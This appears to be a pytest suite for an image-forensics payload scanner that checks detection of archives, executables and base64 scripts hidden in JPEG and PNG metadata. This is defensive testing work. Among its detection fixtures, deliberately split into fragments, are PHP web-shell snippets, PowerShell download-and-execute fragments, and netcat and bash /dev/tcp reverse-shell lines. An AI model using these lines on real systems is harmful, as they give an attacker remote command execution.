"""
test_payload_scan.py  -  files and base64 payloads hidden in metadata
(services/forensics/payload_scan.py, used by strings.py).

WHAT IT CHECKS:
    1. Whole files inside a JPEG comment / APP block or a PNG text chunk:
       ZIP, RAR, 7-Zip, PDF, Windows / Linux / macOS programs, Java, HTML.
    2. Base64 that decodes to a file or a script, also when wrapped like
       XMP wraps it (&#xA; and line breaks).
    3. NOT flagged: base64 pictures (XMP thumbnails, depth maps), unknown
       binary, short IDs, plain text, "MZ" without a program, random bytes.
    4. Data after the image end is left to the trailer check; limits hold.
    5. The new code patterns; one HIGH finding; a whole analysis.

NOTE: Windows Defender deletes repo files that contain whole web-shell or
reverse-shell text, so every such string here is glued together from
pieces with j() when the tests run. Nothing is ever executed.
    Run with:   uv run pytest
"""

import base64
import io
import struct
import zipfile
import zlib

import numpy as np
import pytest
from PIL import Image

from app.schemas.finding import Severity
from app.services.forensics import payload_scan
from app.services.forensics.payload_scan import scan_payloads
from app.services.forensics.strings import CODE_PATTERNS, analyze_strings


def j(*parts: str) -> bytes:
    """Glue pieces into one byte string (keeps whole attack text off disk)."""
    return "".join(parts).encode()


PHP = j("<", "?", "php")


# ----------------------------------------------------------------- helpers --
def comment(payload: bytes) -> bytes:
    return b"\xff\xfe" + struct.pack(">H", len(payload) + 2) + payload


def app1(payload: bytes) -> bytes:
    return b"\xff\xe1" + struct.pack(">H", len(payload) + 2) + payload


def jpeg(*segments: bytes, after_end: bytes = b"") -> bytes:
    buffer = io.BytesIO()
    Image.new("RGB", (64, 48), (90, 120, 160)).save(buffer, "JPEG")
    data = buffer.getvalue()
    return data[:2] + b"".join(segments) + data[2:] + after_end


def png_with_text(text: bytes) -> bytes:
    buffer = io.BytesIO()
    Image.new("RGB", (32, 32)).save(buffer, "PNG")
    data = buffer.getvalue()
    body = b"Comment\x00" + text
    chunk = struct.pack(">I", len(body)) + b"tEXt" + body + struct.pack(">I", zlib.crc32(b"tEXt" + body))
    return data[:33] + chunk + data[33:]          # right after IHDR


def zip_bytes() -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr("note.txt", "hello")
    return buffer.getvalue()


def exe_bytes() -> bytes:
    return b"MZ\x90\x00" + b"\x00" * 60 + payload_scan._DOS + b".\r\r\n$" + b"\x00" * 64


FILES = {
    "zip": (zip_bytes(), "ZIP archive (or Office / JAR file)"),
    "rar": (b"Rar!\x1a\x07\x01\x00" + b"\x00" * 40, "RAR archive"),
    "7z": (b"7z\xbc\xaf\x27\x1c\x00\x04" + b"\x00" * 40, "7-Zip archive"),
    "pdf": (b"%PDF-1.7\n1 0 obj\n<<>>\nendobj\n", "PDF document"),
    "exe": (exe_bytes(), "Windows program (EXE/DLL)"),
    "elf": (b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 40, "Linux program (ELF)"),
    "macho": (b"\xcf\xfa\xed\xfe\x0c\x00\x00\x01" + b"\x00" * 40, "macOS program (Mach-O)"),
    "java": (b"\xca\xfe\xba\xbe\x00\x00\x00\x37" + b"\x00" * 40, "Java class or macOS program"),
    "html": (b"<!DOCTYPE html><html><body>hi</body></html>", "HTML page"),
}


def payloads(data: bytes, mime: str = "image/jpeg"):
    return analyze_strings(data, mime).hidden_payloads


# ------------------------------------------------- 1. files inside blocks --
@pytest.mark.parametrize("name", list(FILES))
def test_file_in_a_comment(name):
    raw, kind = FILES[name]
    found = payloads(jpeg(comment(b"note: " + raw)))
    assert [p.kind for p in found] == [kind]
    assert found[0].how == "file inside metadata"


def test_file_in_an_app_block():
    found = payloads(jpeg(app1(b"Exif\x00\x00" + b"\x00" * 20 + zip_bytes())))
    assert found[0].kind.startswith("ZIP")


def test_file_in_a_png_text_chunk():
    found = payloads(png_with_text(b"%PDF-1.4 hidden"), "image/png")
    assert [p.kind for p in found] == ["PDF document"]


# --------------------------------------------------------------- 2. base64 --
@pytest.mark.parametrize("name", ["zip", "exe", "elf", "pdf"])
def test_base64_file(name):
    raw, kind = FILES[name]
    encoded = base64.b64encode(raw * 8)      # over MIN_BASE64 characters
    found = payloads(jpeg(comment(b"data=" + encoded)))
    assert [(p.kind, p.how) for p in found] == [(kind, "base64 inside metadata")]


def test_base64_script_with_preview():
    script = PHP + j(" sys", "tem($_G", "ET['c']); ?>  ")
    found = payloads(jpeg(comment(base64.b64encode(script * 10))))
    assert found[0].kind == "script or commands"
    assert found[0].preview.startswith(PHP.decode() + " sys")


def test_base64_wrapped_like_xmp():
    encoded = base64.b64encode(j("power", "shell -enc AAAA; Invoke-", "Expression $x ") * 10)
    wrapped = b"&#xA;".join(encoded[i:i + 76] for i in range(0, len(encoded), 76))
    xmp = b'<x:xmpmeta><rdf:Description my:Data="' + wrapped + b'"/></x:xmpmeta>'
    found = payloads(jpeg(app1(b"http://ns.adobe.com/xap/1.0/\x00" + xmp)))
    assert [p.kind for p in found] == ["script or commands"]


# ------------------------------------------------------ 3. not flagged --
@pytest.mark.parametrize("payload", [
    base64.b64encode(b"\xff\xd8\xff\xe0" + bytes(range(256)) * 4),        # XMP thumbnail (JPEG)
    base64.b64encode(b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 4),       # depth map (PNG)
    base64.b64encode(np.random.default_rng(1).bytes(2000)),               # unknown binary
    base64.b64encode(b"just a long harmless caption, nothing more. " * 10),
    b"A1B2C3D4" * 10,                                                     # an ID, too short
    b"MZ is a postcode prefix in some text",                              # MZ without a program
    b"hello world, a plain comment",
], ids=["jpeg-thumb", "png-depth", "binary", "caption", "id", "mz-text", "plain"])
def test_normal_data_is_not_flagged(payload):
    assert payloads(jpeg(comment(payload))) == []


def test_random_binary_gives_no_chance_hits():
    rng = np.random.default_rng(0)
    for _ in range(20):
        blob = rng.bytes(65536)
        assert scan_payloads(blob, [(0, len(blob))], CODE_PATTERNS) == []


# ------------------------------------------------ 4. scope and limits --
def test_after_the_end_is_left_to_the_trailer_check():
    result = analyze_strings(jpeg(after_end=zip_bytes()), "image/jpeg")
    assert result.hidden_payloads == []
    assert result.bytes_after_end > 0          # reported by the trailer finding instead


def test_limits(monkeypatch):
    monkeypatch.setattr(payload_scan, "MAX_HITS", 3)
    segments = [comment(raw) for raw, _ in FILES.values()]
    assert len(payloads(jpeg(*segments))) == 3


def test_huge_base64_is_only_partly_decoded(monkeypatch):
    monkeypatch.setattr(payload_scan, "MAX_DECODE", 1024)
    encoded = base64.b64encode(zip_bytes() + b"\x00" * 50_000)
    found = payloads(jpeg(comment(encoded[:60_000])))
    assert found[0].kind.startswith("ZIP") and found[0].size == 1024


# ------------------------------------------- 5. patterns and findings --
@pytest.mark.parametrize("code", [
    j("<", "?= $_G", "ET[1] ?>"),
    j("ass", "ert($_PO", "ST['x'])"),
    j("preg_", "replace('/a/e', $c, $d)"),
    j("<ifr", 'ame src="http://bad.example">'),
    j("<svg on", 'load="alert(1)">'),
    j("Invoke-", "Expression (New-Object Net.WebClient)"),
    j("[Convert]::From", "Base64String($p)"),
    j("certutil -de", "code in.txt out.exe"),
    j("nc -", "e /bin/", "sh 10.0.0.1 4444"),
    j("bash -i >& /dev/", "tcp/10.0.0.1/8080"),
], ids=["php-short", "assert", "preg-e", "iframe", "onload", "iex", "frombase64", "certutil", "nc", "devtcp"])
def test_new_code_patterns(code):
    result = analyze_strings(jpeg(comment(code)), "image/jpeg")
    assert result.code_like, code


def test_one_high_finding():
    result = analyze_strings(jpeg(comment(zip_bytes()), comment(base64.b64encode(exe_bytes() * 3))), "image/jpeg")
    high = [f for f in result.findings if f.title.endswith("hidden in the metadata")]
    assert len(high) == 1
    assert high[0].severity == Severity.HIGH
    assert high[0].title == "A ZIP archive (or Office / JAR file) is hidden in the metadata"
    assert "Windows program" in high[0].detail
    assert len(high[0].evidence["payloads"]) == 2


def test_encoded_title():
    result = analyze_strings(jpeg(comment(base64.b64encode(exe_bytes() * 3))), "image/jpeg")
    assert "Encoded Windows program (EXE/DLL) hidden in the metadata" in [f.title for f in result.findings]


def test_whole_analysis(client):
    data = jpeg(comment(zip_bytes()))
    response = client.post("/api/analyze", files={"file": ("photo.jpg", data, "image/jpeg")})
    assert response.status_code == 200
    body = response.json()
    assert body["strings"]["hidden_payloads"][0]["kind"].startswith("ZIP")
    assert body["verdict"] != "authentic"
